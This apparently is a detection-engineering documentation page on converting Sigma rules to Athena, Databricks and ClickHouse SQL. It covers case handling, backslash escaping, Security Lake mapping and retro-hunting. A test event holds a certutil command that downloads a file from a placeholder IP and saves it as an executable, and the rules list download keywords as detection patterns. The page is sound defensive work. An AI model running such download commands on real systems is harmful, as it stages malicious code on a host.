---
icon: database
title: SQL data lakes
description: Convert Sigma to Athena, Databricks and ClickHouse SQL, point it at the right table, and decide which hunts belong in the lake instead of the SIEM.
badges: ["Athena", "Databricks", "ClickHouse"]
---

> [!TIP] Page summary
> Alert from the SIEM and retro-hunt in the lake. Set the table with a pipeline, write case-insensitive regexes with an inline `(?i)`, and expect ClickHouse to compare plain values and lists with their case.

SigmaHQ has published a rule for a technique you hadn't covered. Would it have matched anything last spring? Your SIEM may keep only 30 to 90 days of the sources you use for alerts because indexing is expensive. A data lake can give you a year or more to search.

You may also find events in the lake that you don't index in your SIEM, such as DNS queries, VPC flow logs and raw endpoint detection and response (EDR) exports. If you store these as Parquet files in S3 or as Delta tables and pay by the byte scanned, the date range you search has a direct bearing on cost.

Keep routine alerting in the SIEM, where you already have a scheduler, a case queue and suppression logic. For the older events, use the pySigma backend for your lake's query engine. Before trusting a quiet result, check how that engine compares upper and lower case.

## One rule in three dialects

Compare how each engine ignores case in SigmaHQ's [certutil download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) below. The two page pipelines only name the table, `security_lake.process_activity` for Athena and `edr.process_events` for ClickHouse, which stand in for wherever your process events live.

```sigma live targets="athena,databricks,clickhouse" [Certutil download]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - 'urlcache '
      - 'verifyctl '
      - 'URL '
  selection_http:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```yaml pipeline target="athena" focus="6-7"
name: Athena table
priority: 100
transformations:
  - id: athena_table
    type: set_state
    key: table_name
    val: security_lake.process_activity
```
```yaml pipeline target="clickhouse" focus="6-7"
name: ClickHouse table
priority: 100
transformations:
  - id: clickhouse_table
    type: set_state
    key: table
    val: edr.process_events
```
```json events
[
  {"_expect": true, "_note": "A loader fetches its second stage with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://198.51.100.20/a.txt a.exe"},
  {"_expect": false, "_note": "An administrator dumps a certificate to check its expiry", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil.exe -dump C:\\certs\\web.cer"}
]
```

Each backend chose a different way to honour Sigma's case-insensitive matching, and that choice decides what the query costs.

| Engine | `endswith` and `contains` | Plain equality | `\|re` |
|---|---|---|---|
| Athena | `LOWER(field) LIKE ... ESCAPE '\'` | `LOWER(field) = 'value'` | `REGEXP_LIKE` with `(?i)` |
| Databricks | `endswith(lower(field), ...)`, `contains(lower(field), ...)`, or `rlike '(?iu)...'` for lists | `lower(field) = 'value'` | `rlike` with `(?iu)` |
| ClickHouse | `ILIKE` | `field = 'Value'` and `IN ('Value')`, both case-sensitive | `match()` with `(?i)` |

Every hunt in Athena should carry a date range on the partition column, and the converted query does not add one. Athena and Databricks lower every column they compare, so the engine has to read and transform every row it filters. On a partitioned Parquet table that is fine, because the cost is in the bytes scanned, which partition pruning changes and the `WHERE` clause does not.

Databricks writes the condition alone, with no `SELECT` or `FROM`, so you can drop it into a hunting query of your own. The `dbsql` format adds the rule title as a comment above it.

## Case on ClickHouse

Password sprayers often try the built-in administrator account, and Windows logs event 4625 with `TargetUserName` spelled the way the client sent it. The rule below looks for those failures, and the ClickHouse tab lets you compare its `TargetUserName` condition with the other two.

```sigma live tutorial targets="clickhouse,athena,databricks" [Built-in administrator failures, broken]
title: Failed logons to the built-in administrator
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    TargetUserName: Administrator
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A spray tool types the name with a capital A", "EventID": 4625, "TargetUserName": "Administrator"},
  {"_expect": true, "_note": "Another tool sends it in lower case", "EventID": 4625, "TargetUserName": "administrator"},
  {"_expect": false, "_note": "A user mistypes their own password", "EventID": 4625, "TargetUserName": "alice"}
]
```

ClickHouse writes `TargetUserName='Administrator'`, which misses the lower-case attempt, though both events match the Sigma rule. A list of names becomes `IN (...)` and misses it too. The [SQLite](/docs/sqlite) backend makes the same choice. Before reading on, try to change the rule so that all three engines ignore case.

> [!SUCCESS]- Show the answer
> A regex with an inline `(?i)` ignores case on all three, and the `^` and `$` anchors keep it an exact match. Prefer it to the `|re|i` modifier if you convert with sigma-cli, where the Athena backend drops the `i` without an error.

```sigma live targets="clickhouse,athena,databricks" focus="8" [Built-in administrator failures, fixed]
title: Failed logons to the built-in administrator
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    TargetUserName|re: '(?i)^administrator$'
  condition: selection
level: low
```
```json events
[
  {"_expect": true, "_note": "A spray tool types the name with a capital A", "EventID": 4625, "TargetUserName": "Administrator"},
  {"_expect": true, "_note": "Another tool sends it in lower case", "EventID": 4625, "TargetUserName": "administrator"},
  {"_expect": false, "_note": "A user mistypes their own password", "EventID": 4625, "TargetUserName": "alice"}
]
```

Rewrite only the equalities on names that people or attackers type, such as user names, host names and domains. Most of the others in SigmaHQ compare values a program writes in one fixed form, such as event IDs, `OriginalFileName` and CloudTrail `eventName`.

## Backslashes on Athena

`sigma convert` writes every backslash twice for Athena, up to backend 0.3.0, while the queries on this site are ready to run. Inside `LIKE ... ESCAPE '\'` a pair means one backslash, so `endswith` and `contains` work. Elsewhere Athena reads both characters, so `= 'c:\\windows\\system32\\svchost.exe'` and `\\d` in a regex match nothing, and it raises no error for either. Pass this pipeline to `sigma convert -p`, and leave it out of the Studio.

```yaml [athena_backslashes.yml]
name: Athena single backslashes
priority: 100
allowed_backends: [athena]
postprocessing:
  - id: single_backslashes
    type: template
    template: |-
      {%- set parts = query.split("'") -%}
      {%- for part in parts -%}
        {%- set like = (parts[loop.index] | default("")).startswith(" ESCAPE") -%}
        {{- part if like else part.replace("\\\\", "\\") -}}
        {{- "'" if not loop.last -}}
      {%- endfor -%}
```

Check full paths first. An extra backslash can prevent a match in an exclusion. Also try an event where the filter field is null. Athena drops that event, and [Field availability](/docs/field-availability#engine-behaviour-by-state) shows how the other engines handle it.

## Security Lake tables

If your lake is Amazon Security Lake, the Athena backend ships an `athena_security_lake_table_name` pipeline that picks the table from the rule's log source. A CloudTrail rule goes to `amazon_security_lake_table_<region>_cloud_trail_mgmt_2_0`, with the region read from a pipeline variable, so the page pipeline below sets `backend_aws_table_region`.

A CloudTrail rule converted with that table pipeline alone runs against columns that do not exist. Security Lake stores CloudTrail in the Open Cybersecurity Schema Framework (OCSF), with `eventName` in `api.operation` and `eventSource` in `api.service.name`. The page pipeline adds that mapping.

```sigma live targets="athena@athena_security_lake_table_name" [CloudTrail logging stopped]
title: CloudTrail logging stopped
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: cloudtrail.amazonaws.com
    eventName:
      - StopLogging
      - DeleteTrail
  condition: selection
level: high
```
```yaml pipeline target="athena" focus="4-5,10-12"
name: CloudTrail in OCSF
priority: 100
vars:
  backend_aws_table_region: eu-west-1
transformations:
  - id: cloudtrail_to_ocsf
    type: field_name_mapping
    mapping:
      eventSource: api.service.name
      eventName: api.operation
      sourceIPAddress: src_endpoint.ip
```
```json events
[
  {"_expect": true, "_note": "An intruder stops the trail before acting", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"},
  {"_expect": false, "_note": "A pipeline reads the trail's status", "eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus"}
]
```

Map only the fields the rules use, and extend the list when a new rule fails, which the [strict mapping](/docs/data-quality/field-mapping#failing-on-unknown-fields) pattern turns into a CI error instead of a silent miss. The test events keep CloudTrail's own names, because target pipelines don't apply to them.

Look at the date range before you run the converted query. Athena charges by volume. Without a time limit on the predicate, you can end up paying to scan the whole bucket for a rule that needs only the events from the last hour.

On Security Lake 2.0, the partitions are `time_dt`, `region` and `accountid`. If you're adapting a query from version 1.0, you'll have seen the `eventDay` string in `YYYYMMDD` form instead. AWS's [query examples for source version 2](https://docs.aws.amazon.com/security-lake/latest/userguide/subscriber-query-examples2.html) show the newer layout.

For an hourly rule, use a wrapper that restricts `time_dt` to the hour you want and filters for the accounts in scope before applying the Sigma condition. A `template` postprocessing step can add that restriction to each query you convert.

```yaml [time-bound.yml]
name: Last 75 minutes
priority: 100
postprocessing:
  - id: time_bound
    type: template
    template: |-
      SELECT * FROM ({{ query }}) WHERE time_dt > current_timestamp - INTERVAL '75' MINUTE
```

Check the parentheses in the result. If a rule has a top-level `OR`, appending `AND time_dt > ...` to the query text could leave part of the rule outside the time limit. In the CloudTrail example below, the page pipeline puts the rule in a subquery so the time limit applies to the whole result.

```sql
SELECT * FROM (
  SELECT * FROM amazon_security_lake_table_eu_west_1_cloud_trail_mgmt_2_0 WHERE ...
) WHERE time_dt > ...
```

Run `EXPLAIN` on one converted query to confirm the scan stays inside the partitions you expect.

## Twenty SigmaHQ rules

All three backends keep the Sysmon field names, so a high conversion rate says only that the SQL is valid. ClickHouse 1.1.1 and Databricks 0.2.1 converted all twenty SigmaHQ rules from the Windows, Linux and AWS folders. Athena 0.2.0 converted nineteen, refusing `aws_iam_backdoor_users_keys` because it does not support `fieldref` with `contains`.

Most of your work goes into mapping columns. Each backend assumes one wide table with a column per Sigma field. Real lakes hold FDR exports with `event_simpleName`, OCSF with nested structs, or Sysmon XML flattened by whoever wrote the ingest job. The ClickHouse backend's `clickhouse_clicksiem` pipeline maps six Windows fields to one specific product's schema, so outside that product, you write a field mapping per table, one page pipeline each, and keep them in Git next to the table definitions.

## Retro-hunting with the converted predicate

Put a converted predicate inside a hand-written query that adds the date range and the grouping. The query below wraps the Databricks output of SigmaHQ's certutil rule, pasted unchanged into lines 4 to 6. It answers the question a hunt starts with, which hosts did this and when did they start.

```sql [retro-hunt.sql]
SELECT host, min(event_time) AS first_seen, max(event_time) AS last_seen, count(*) AS hits
FROM edr.process_events
WHERE event_date >= date_sub(current_date(), 365)
  AND (endswith(lower(Image), '\\certutil.exe') OR lower(OriginalFileName) = 'certutil.exe')
  AND (CommandLine rlike '(?iu).*(urlcache\\ |verifyctl\\ |URL\\ ).*')
  AND contains(lower(CommandLine), 'http')
GROUP BY host
ORDER BY first_seen
```

An unusually early `first_seen` on one host gives you a starting point for an investigation. If many hosts first appear on the same day, check the deployment records before deciding what happened. Once you've confirmed a routine rollout, you can put the relevant hosts in a [filter](/docs/filtering) before deploying the rule in your SIEM.

## Scheduling in the lake

None of the three engines raises alerts the way a SIEM does, so each lake detection needs a scheduler around it. The Databricks backend has a `lakewatch` output format and ClickHouse has `clickdetect`, which writes each rule as YAML with its query, level, group and an `active` flag.

For Athena, let EventBridge Scheduler run the query on a timer and send non-empty results to the SIEM as a single event, so the case queue stays in one place. Whatever runs the query, give it a look-back longer than its interval. Objects reach S3 in batches, and a query that only reads the last hour misses files that arrive late.

## References

- [pySigma Athena backend on PyPI](https://pypi.org/project/pysigma-backend-athena/)
- [pySigma Databricks backend](https://github.com/alexott/pySigma-backend-databricks)
- [pySigma ClickHouse backend on PyPI](https://pypi.org/project/pysigma-backend-clickhouse/)
- [SigmaHQ: certutil download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [OCSF schema: API Activity](https://schema.ocsf.io/classes/api_activity)
- [AWS: Security Lake queries for source version 2 (OCSF 1.1.0)](https://docs.aws.amazon.com/security-lake/latest/userguide/subscriber-query-examples2.html)
- [AWS Cloud Operations: Optimize querying CloudTrail logs with partitioning in Athena](https://aws.amazon.com/blogs/mt/optimize-querying-aws-cloudtrail-logs-with-partitioning-in-amazon-athena)
- [ASD: Best practices for event logging and threat detection](https://www.cyber.gov.au/publication/best-practices-for-event-logging-and-threat-detection)
